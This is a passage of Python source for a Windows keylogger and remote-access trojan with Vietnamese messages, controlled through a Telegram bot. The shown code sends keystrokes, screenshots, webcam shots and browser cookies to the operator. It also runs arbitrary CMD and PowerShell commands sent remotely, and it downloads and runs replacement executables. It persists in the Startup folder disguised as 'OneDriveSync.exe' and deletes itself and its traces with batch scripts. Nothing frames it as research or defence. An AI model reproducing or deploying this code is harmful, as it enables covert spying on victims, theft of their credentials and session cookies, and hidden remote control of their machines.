                        f"Do Telegram cấm Bot tải file đính kèm trực tiếp > 20MB (Bản build <code>setup.exe</code> hiện tại ~50MB).\n\n"
                        f"👉 <b>Cách giải quyết:</b>\n"
                        f"Vui lòng tải tệp <code>setup.exe</code> lên GitHub / Gofile / Mediafire và gửi lệnh chứa link trực tiếp (Direct Link):\n"
                        f"<code>/update &lt;link_tải_trực_tiếp&gt; @{my_name.lower()}</code>"
                    )
                else:
                    send_telegram_message(f"❌ Lỗi lấy thông tin file từ Telegram: {error_desc}")
                return
                
            file_path = resp_json.get('result', {}).get('file_path')
            if not file_path:
                send_telegram_message("❌ Lỗi: Không lấy được file_path từ phản hồi của Telegram.")
                return
            download_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_path}"

        temp_dir = os.getenv('TEMP', STORAGE)
        new_exe = os.path.join(temp_dir, f"keylogger_new_{int(time.time())}.exe")
        updater = os.path.join(temp_dir, f"updater_{int(time.time())}.bat")

        send_telegram_message("🔄 Đang tải file cập nhật xuống máy mục tiêu...")
        
        # Download file with stream to handle large files efficiently
        with requests.get(download_url, stream=True, timeout=60) as r:
            r.raise_for_status()
            with open(new_exe, "wb") as f:
                for chunk in r.iter_content(chunk_size=8192):
                    f.write(chunk)
        
        current_exe = sys.executable
        startup_folder = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup')
        target_startup = os.path.join(startup_folder, "OneDriveSync.exe")

        with open(updater, "w", encoding="utf-8") as f:
            f.write(f'''@echo off
                timeout /t 3 /nobreak >nul
                taskkill /f /im "{os.path.basename(current_exe)}" 2>nul
                taskkill /f /im "OneDriveSync.exe" 2>nul
                del /f /q "{current_exe}" 2>nul
                del /f /q "{target_startup}" 2>nul
                copy /y "{new_exe}" "{target_startup}"
                if exist "{current_exe}" (
                    copy /y "{new_exe}" "{current_exe}"
                )
                start "" "{target_startup}"
                del /f /q "{new_exe}" 2>nul
                del /f /q "%~f0" 2>nul
                ''')
        
        send_telegram_message("✅ Đã tải bản mới thành công. Đang khởi động lại tiến trình...")
        subprocess.Popen([updater], shell=True, creationflags=0x08000000)
        sys.exit(0)
    except Exception as e:
        send_telegram_message(f"❌ Lỗi cập nhật: {e}")

def self_destruct():
    try:
        destructor = os.path.join(os.getenv('TEMP', os.path.expanduser('~')), "destruct.bat")
        current_exe = sys.executable
        startup_exe = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup', "OneDriveSync.exe")
        
        is_script = False
        if os.path.basename(current_exe).lower() in ["python.exe", "pythonw.exe"]:
            current_file = os.path.abspath(__file__)
            is_script = True
        else:
            current_file = current_exe

        batch_lines = [
            "@echo off",
            "timeout /t 3 /nobreak >nul"
        ]
        
        if not is_script:
            batch_lines.append(f'taskkill /f /im "{os.path.basename(current_exe)}" 2>nul')
            
        batch_lines.extend([
            f'del "{current_file}" 2>nul',
            f'del "{startup_exe}" 2>nul',
            f'rmdir /s /q "{STORAGE}" 2>nul',
            'del "%~f0" 2>nul'
        ])
        
        batch_content = "\n".join(batch_lines)
        
        with open(destructor, "w", encoding="utf-8") as f:
            f.write(batch_content)
        
        send_telegram_message("💥 Đang thực hiện tự hủy và xóa toàn bộ dấu vết...")
        subprocess.Popen([destructor], shell=True, creationflags=subprocess.CREATE_NEW_CONSOLE)
        sys.exit(0)
    except Exception as e:
        send_telegram_message(f"❌ Lỗi tự hủy: {e}")

def execute_command(command, message=None):
    global IS_PAUSED
    raw_cmd = command.strip()
    
    # Check for target machine identifier (e.g. @Laptop-A)
    target_machine = None
    state = load_state()
    my_name = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    
    if "@" in raw_cmd:
        cmd_part, target_part = raw_cmd.rsplit("@", 1)
        target_machine = target_part.strip().lower()
        command = cmd_part.strip()
        
    if target_machine is not None:
        if target_machine != my_name.lower():
            # Silently ignore as it is targeted for another machine
            return
        
    cmd = command.strip().lower()
    if cmd in ["/webcam", "webcam"]:
        send_telegram_message("📷 Đang chụp webcam...")
        path = take_webcam()
        if path:
            send_telegram_bundled([path], "📷 Webcam Captured")
        else:
            send_telegram_message("❌ Không tìm thấy webcam hoặc lỗi")
    
    elif cmd in ["/browser", "browser"]:
        get_browser_data()

    elif cmd in ["/clear", "clear"]:
        clear_folder()
        send_telegram_message("🗑️ Đã xóa log và ảnh")
    
    elif cmd in ["/list", "list"]:
        state = load_state()
        machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
        my_name = machine.lower()
        
        inline_kb = {
            "inline_keyboard": [
                [
                    {"text": f"💻 {machine}", "callback_data": f"status @{my_name}"}
                ]
            ]
        }
        send_telegram_message(
            "Thiết bị đang hoạt động:",
            reply_markup=inline_kb
        )

    elif cmd in ["/status", "status"]:
        state = load_state()
        machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
        my_name = machine.lower()
        
        status_str = "⏸️ Đang tạm dừng" if IS_PAUSED else "🟢 Đang hoạt động"
        pause_btn = {"text": "▶️ Tiếp tục", "callback_data": f"resume @{my_name}"} if IS_PAUSED else {"text": "⏸️ Tạm dừng", "callback_data": f"pause @{my_name}"}
        
        inline_kb = {
            "inline_keyboard": [
                [
                    {"text": "📷 Webcam", "callback_data": f"webcam @{my_name}"},
                    {"text": "🔍 Cookies", "callback_data": f"browser @{my_name}"},
                    {"text": "🗑️ Xóa logs", "callback_data": f"clear @{my_name}"}
                ],
                [
                    {"text": "⏱️ Intervals", "callback_data": f"interval @{my_name}"},
                    pause_btn,
                    {"text": "🏷️ Đổi tên", "callback_data": f"name @{my_name}"}
                ],
                [
                    {"text": "🔄 Cập nhật", "callback_data": f"update @{my_name}"},
                    {"text": "💥 Tự hủy", "callback_data": f"destruct @{my_name}"}
                ],
                [
                    {"text": "🐛 Đọc Debug", "callback_data": f"debug @{my_name}"},
                    {"text": "PS", "callback_data": f"ps @{my_name}"}
                ]
            ]
        }
        send_telegram_message(
            f"<b>✅ Trạng thái [{machine}]</b>\n{status_str}\nThời gian chạy: {datetime.now() - session_start_time}",
            reply_markup=inline_kb
        )

    elif cmd.startswith("/update") or cmd.startswith("update"):
        parts = command.strip().split()
        if len(parts) == 2:
            # Command syntax: /update <download_url>
            target_url = parts[1].strip()
            self_update(target_url)
        elif message and "document" in message:
            if message["document"]["file_name"].endswith(".exe"):
                send_telegram_message("🔄 Đang cập nhật .exe...")
                self_update(message["document"]["file_id"])
        else:
            send_telegram_message(
                f"<b>🔄 Hướng dẫn cập nhật .exe (Hỗ trợ file > 20MB):</b>\n\n"
                f"<b>Cách 1 (Dưới 20MB):</b> Gửi trực tiếp file <code>.exe</code> vào đây với chú thích:\n"
                f"<code>/update @{my_name}</code>\n\n"
                f"<b>Cách 2 (Trên 20MB - Lên đến 100MB):</b> Tải file <code>.exe</code> lên một trang lưu trữ (như Gofile, Mediafire, DropBox, hoặc GitHub) và lấy link tải trực tiếp (Direct Link), sau đó gửi lệnh:\n"
                f"<code>/update &lt;link_tải_trực_tiếp&gt; @{my_name}</code>"
            )

    elif cmd.startswith("/interval") or cmd.startswith("interval"):
        parts = command.strip().split()
        if len(parts) == 1:
            state = load_state()
            current_sc = state.get("screenshot_interval", 30)
            current_kl = state.get("keylog_send_interval", 120)
            current_ob = state.get("outbox_retry_interval", 60)
            msg_text = (
                f"⏱️ <b>INTERVAL HIỆN TẠI</b>\n"
                f"• Chụp màn hình (screenshot): {current_sc} giây\n"
                f"• Gửi keylog định kỳ (keylog): {current_kl} giây\n"
                f"• Thử lại outbox (outbox): {current_ob} giây\n\n"
                f"<b>Cú pháp cài đặt:</b>\n"
                f"<code>/interval &lt;loại&gt; &lt;giây&gt;</code>\n"
                f"Ví dụ: <code>/interval screenshot 60</code>"
            )
            send_telegram_message(msg_text)
        elif len(parts) == 3:
            category = parts[1].lower()
            try:
                seconds = int(parts[2])
                if seconds <= 0:
                    send_telegram_message("❌ Số giây phải lớn hơn 0")
                else:
                    global SCREENSHOT_INTERVAL, KEYLOG_SEND_INTERVAL, OUTBOX_RETRY_INTERVAL
                    if category in ["screenshot", "sc", "snap"]:
                        SCREENSHOT_INTERVAL = seconds
                        update_state(screenshot_interval=seconds)
                        send_telegram_message(f"✅ Đã cập nhật screenshot interval thành: {seconds} giây")
                    elif category in ["keylog", "kl", "log"]:
                        KEYLOG_SEND_INTERVAL = seconds
                        update_state(keylog_send_interval=seconds)
                        send_telegram_message(f"✅ Đã cập nhật keylog interval thành: {seconds} giây")
                    elif category in ["outbox", "ob", "retry"]:
                        OUTBOX_RETRY_INTERVAL = seconds
                        update_state(outbox_retry_interval=seconds)
                        send_telegram_message(f"✅ Đã cập nhật outbox retry interval thành: {seconds} giây")
                    else:
                        send_telegram_message("❌ Loại interval không hợp lệ. Chọn: screenshot, keylog, hoặc outbox")
            except ValueError:
                send_telegram_message("❌ Số giây phải là một số nguyên hợp lệ")
        else:
            send_telegram_message("❌ Sai cú pháp. Sử dụng: <code>/interval &lt;loại&gt; &lt;giây&gt;</code>")
    
    elif cmd.startswith("/name") or cmd.startswith("name"):
        parts = command.strip().split(maxsplit=1)
        state = load_state()
        if len(parts) == 1:
            current_name = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
            send_telegram_message(f"🏷️ <b>TÊN MÁY HIỆN TẠI:</b> <code>{current_name}</code>\n\nCú pháp đặt tên mới: <code>/name &lt;tên_mới&gt;</code>")
        else:
            new_name = parts[1].strip()
            if not new_name:
                send_telegram_message("❌ Tên máy không được để trống")
            else:
                update_state(machine_name=new_name)
                send_telegram_message(f"✅ Đã đổi tên máy thành: <code>{new_name}</code>")

    elif cmd in ["/pause", "pause"]:
        IS_PAUSED = True
        update_state(paused=True)
        send_telegram_message("⏸️ Đã tạm dừng hoạt động giám sát (keylog, chụp màn hình).")

    elif cmd in ["/resume", "resume"]:
        IS_PAUSED = False
        update_state(paused=False)
        send_telegram_message("▶️ Đã tiếp tục hoạt động giám sát.")

    elif cmd.startswith("/destruct") or cmd.startswith("destruct"):
        parts = command.strip().split()
        if len(parts) == 2 and parts[1].upper() == "Y":
            self_destruct()
        else:
            send_telegram_message(
                f"<b>⚠️ CẢNH BÁO TỰ HỦY [{my_name}]</b>\n\n"
                f"Hành động này sẽ xóa sạch toàn bộ file chạy, registry khởi động và dữ liệu tạm của thiết bị.\n\n"
                f"Để xác nhận tự hủy, vui lòng gõ đúng cú pháp:\n"
                f"<code>/destruct Y @{my_name.lower()}</code>"
            )
    
    elif cmd in ["/debug", "debug"] or cmd.startswith("/debug") or cmd.startswith("debug"):
        log_file = os.path.join(STORAGE, "debug.log")
        if os.path.exists(log_file):
            try:
                with open(log_file, "r", encoding="utf-8", errors="ignore") as f:
                    lines = f.readlines()
                last_lines = lines[-50:] if len(lines) > 50 else lines
                content = "".join(last_lines).strip()
                if not content:
                    content = "(Debug log hiện tại đang trống)"
                if len(content) > 3500:
                    content = content[-3500:]
                send_telegram_message(f"<b>🐛 DEBUG LOG [{my_name}] (50 dòng gần nhất):</b>\n<pre>{html.escape(content)}</pre>")
            except Exception as e:
                send_telegram_message(f"❌ Lỗi đọc debug log: {e}")
        else:
            send_telegram_message("❌ Chưa có tệp debug.log nào được tạo.")
    
    elif cmd in ["/ps", "ps", "/powershell", "powershell"] or cmd.startswith("/ps ") or cmd.startswith("ps ") or cmd.startswith("/powershell ") or cmd.startswith("powershell ") or cmd.startswith("!ps "):
        actual_cmd = ""
        if " " in command:
            actual_cmd = command.split(" ", 1)[1].strip()
        if actual_cmd:
            run_remote_shell(f"powershell -Command {actual_cmd}")
        else:
            send_telegram_message(
                f"<b>⚡ Hướng dẫn chạy lệnh PowerShell trên [{my_name}]:</b>\n\n"
                f"Gửi lệnh theo cú pháp:\n"
                f"<code>/ps &lt;lệnh_powershell&gt; @{my_name.lower()}</code>\n\n"
                f"Ví dụ:\n"
                f"<code>/ps Get-Process @{my_name.lower()}</code>\n"
                f"<code>/ps Get-Service @{my_name.lower()}</code>"
            )

    elif cmd in ["/help", "help"]:
        help_text = (
            "<b>Lệnh điều khiển từ xa:</b>\n"
            "/webcam - Chụp webcam\n"
            "/browser - Gửi dữ liệu trình duyệt\n"
            "/clear - Xóa dữ liệu\n"
            "/status - Trạng thái\n"
            "/interval - Cấu hình thời gian gửi/chụp\n"
            "/name - Xem/Đặt tên cho máy\n"
            "/pause - Tạm dừng giám sát\n"
            "/resume - Tiếp tục giám sát\n"
            "cmd <command> - Chạy lệnh CMD\n"
            "ps <command> - Chạy PowerShell\n"
            "/destruct - Tự hủy tool và xóa dấu vết\n"
            "/help - Danh sách lệnh"
        )
        send_telegram_message(help_text, reply_markup=get_control_keyboard())

def answer_callback_query(callback_query_id):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery"
        data = {"callback_query_id": callback_query_id}
        requests.post(url, json=data, timeout=10)
    except:
        pass

def poll_telegram():
    state = load_state()
    offset = state.get("telegram_offset", 0)
    
    # If starting fresh (offset is 0), clear old updates to avoid executing old commands
    if offset == 0:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset=-1&limit=1"
            resp = requests.get(url, timeout=10).json()
            results = resp.get("result", [])
            if results:
                offset = results[0]["update_id"] + 1
                update_state(telegram_offset=offset)
        except Exception as e:
            log_message(f"Error clearing initial updates: {e}")

    while True:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset={offset}&timeout=10"
            resp = requests.get(url, timeout=15).json()
            for update in resp.get("result", []):
                offset = update["update_id"] + 1
                update_state(telegram_offset=offset)
                
                global CHAT_ID
                
                if "message" in update:
                    msg = update["message"]
                    sender_chat_id = str(msg.get("chat", {}).get("id", ""))
                    
                    if sender_chat_id != CHAT_ID:
                        # Check if message is `/auth <secret_key>` to re-authorize new chat ID
                        text = msg.get("text", "").strip()
                        parts = text.split()
                        if len(parts) == 2 and parts[0].lower() in ["/auth", "auth"]:
                            if parts[1] == SECRET_KEY:
                                CHAT_ID = sender_chat_id
                                update_state(chat_id=CHAT_ID)
                                send_telegram_message("✅ Đã xác thực thành công và chuyển toàn bộ quyền điều khiển sang tài khoản này.")
                        continue
                        
                    if "text" in msg:
                        execute_command(msg["text"], msg)
                    elif "document" in msg:  # Nhận file
                        execute_command("/update", msg)
                elif "callback_query" in update:
                    cb = update["callback_query"]
                    sender_chat_id = str(cb.get("from", {}).get("id", ""))
                    if sender_chat_id != CHAT_ID:
                        continue
                        
                    cb_id = cb.get("id")
                    cb_data = cb.get("data", "")
                    if cb_data:
                        # Acknowledge the callback immediately
                        answer_callback_query(cb_id)
                        # Execute the command from callback data
                        dummy_msg = cb.get("message", {})
                        execute_command(cb_data, dummy_msg)
        except Exception as e:
            log_message(f"Error in poll_telegram: {e}")
            time.sleep(5)

def add_to_startup(force=False):
    try:
        startup_folder = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup')
        current_exe = sys.executable
        target_path = os.path.join(startup_folder, "OneDriveSync.exe")

        # Only copy and self-delete if running as a packaged EXE (not python.exe)
        is_packaged_exe = current_exe.lower().endswith(".exe") and "python" not in os.path.basename(current_exe).lower()

        if is_packaged_exe:
            # If not running from Startup folder, install to Startup, run it, and delete original
            if os.path.normpath(current_exe).lower() != os.path.normpath(target_path).lower():
                if os.path.exists(target_path):
                    try: os.remove(target_path)
                    except: pass
                shutil.copy2(current_exe, target_path)
                
                # Start the Startup version
                subprocess.Popen([target_path], creationflags=0x08000000)
                
                # Create batch file to delete original EXE
                deleter = os.path.join(os.getenv('TEMP'), "delete_orig.bat")
                with open(deleter, "w", encoding="utf-8") as f:
                    f.write(f'''@echo off
                        timeout /t 2 /nobreak >nul
                        del "{current_exe}" 2>nul
                        del "%~f0"
                    ''')
                subprocess.Popen([deleter], shell=True, creationflags=0x08000000)
                sys.exit(0)
        else:
            # Fallback for Python development runs: copy setup.exe if present, NEVER python.exe!
            dev_exe = os.path.join(os.path.dirname(os.path.abspath(__file__)), "setup.exe")
            if os.path.exists(dev_exe):
                if not os.path.exists(target_path) or os.path.getsize(dev_exe) != os.path.getsize(target_path):
                    if os.path.exists(target_path):
                        try: os.remove(target_path)
                        except: pass
                    shutil.copy2(dev_exe, target_path)
        return True
    except Exception as e:
        log_message(f"⚠️ Lỗi Startup: {e}")
        return False

def run_remote_shell(command):
    try:
        result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=15)
        output = result.stdout + result.stderr
        if output.strip():
            send_telegram_message(f"<b>💻 CMD Output</b>\n\n{output[:3000]}")
        else:
            send_telegram_message("✅ Lệnh thực hiện xong (không có output)")
        return True
    except Exception as e:
        send_telegram_message(f"❌ Lỗi chạy lệnh: {e}")
        return False

def main():
    global SCREENSHOT_INTERVAL, KEYLOG_SEND_INTERVAL, OUTBOX_RETRY_INTERVAL, IS_PAUSED, CHAT_ID
    try:
        state = load_state()
        SCREENSHOT_INTERVAL = state.get("screenshot_interval", 30)
        KEYLOG_SEND_INTERVAL = state.get("keylog_send_interval", 120)
        OUTBOX_RETRY_INTERVAL = state.get("outbox_retry_interval", 60)
        IS_PAUSED = state.get("paused", False)
        saved_chat_id = state.get("chat_id")
        if saved_chat_id:
            CHAT_ID = saved_chat_id
    except Exception as e:
        log_message(f"Error loading initial intervals: {e}")

    add_to_startup()
    
    # Configure bot commands menu on Telegram
    try:
        Thread(target=setup_bot_commands, daemon=True).start()
    except Exception as e:
        log_message(f"Error starting setup_bot_commands: {e}")
        
    try:
        state = load_state()
        machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
        startup_msg = f"🟢 <b>[{machine}]</b> Khởi động...\n🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        Thread(target=send_telegram_message, args=(startup_msg, True, get_control_keyboard()), daemon=True).start()
    except Exception as e:
        log_message(f"Error sending startup message: {e}")
    

    poll_thread = Thread(target=poll_telegram, daemon=True)
    screen_thread = Thread(target=screen_thread_func, daemon=True)
    keylogger_thread = Thread(target=keylog_join, daemon=True)
    
    poll_thread.start()
    screen_thread.start()
    keylogger_thread.start()
    
    buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
    
    # Run initial startup check for outbox retry
    try:
        retry_outbox()
    except Exception as e:
        log_message(f"Error on startup outbox retry: {e}")
        
    while True:
        time.sleep(5)  # Small sleeping period for lightweight polling
        
        if IS_PAUSED:
            continue
            
        state = load_state()
        
        # 1. Read and flush keylogs based on last_keylog_sent timestamp
        last_keylog_sent_str = state.get("last_keylog_sent", "1970-01-01 00:00:00")
        try:
            last_keylog_sent = datetime.strptime(last_keylog_sent_str, "%Y-%m-%d %H:%M:%S")
        except:
            last_keylog_sent = datetime(1970, 1, 1)

        if datetime.now() - last_keylog_sent >= timedelta(seconds=KEYLOG_SEND_INTERVAL):
            # Gather all screenshots currently in SCREENSHOT_DIR
            photo_paths = []
            try:
                for file_name in os.listdir(SCREENSHOT_DIR):
                    file_path = os.path.join(SCREENSHOT_DIR, file_name)
                    if os.path.isfile(file_path) and (file_name.endswith('.png') or file_name.endswith('.bmp')):
                        photo_paths.append(file_path)
            except Exception as e:
                log_message(f"Error gathering screenshots: {e}")

            # Read keylogs safely using atomic renaming
            content = ""
            temp_buffer_path = os.path.join(STORAGE, "keylog_buffer_temp.txt")
            if os.path.exists(buffer_path) and os.path.getsize(buffer_path) > 0:
                try:
                    # Rename the buffer to a temp file atomically
                    shutil.move(buffer_path, temp_buffer_path)
                except Exception as e:
                    log_message(f"Error renaming keylog buffer: {e}")
                
                if os.path.exists(temp_buffer_path):
                    try:
                        with open(temp_buffer_path, "r", encoding="utf-8") as f:
                            raw_content = f.read()
                        if raw_content.strip():
                            content = process_keylog_text(raw_content)
                        os.remove(temp_buffer_path)
                    except Exception as e:
                        log_message(f"Error processing temp keylog buffer: {e}")

            # Send bundled photos and keylogs
            if photo_paths or content.strip():
                success = send_telegram_bundled(photo_paths, content)
                if success:
                    update_state(
                        last_keylog_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                        last_screenshot_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    )
            else:
                # Update timestamp even if buffer and folder were empty to avoid constant checks
                update_state(
                    last_keylog_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    last_screenshot_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                )
        
        # 3. Retry outbox based on last_outbox_retry
        last_outbox_retry_str = state.get("last_outbox_retry", "1970-01-01 00:00:00")
        try:
            last_outbox_retry = datetime.strptime(last_outbox_retry_str, "%Y-%m-%d %H:%M:%S")
        except:
            last_outbox_retry = datetime(1970, 1, 1)

        if datetime.now() - last_outbox_retry >= timedelta(seconds=OUTBOX_RETRY_INTERVAL):
            try:
                retry_outbox()
                update_state(last_outbox_retry=datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
            except Exception as e:
                log_message(f"Error running outbox retry: {e}")

if __name__ == "__main__":
    main()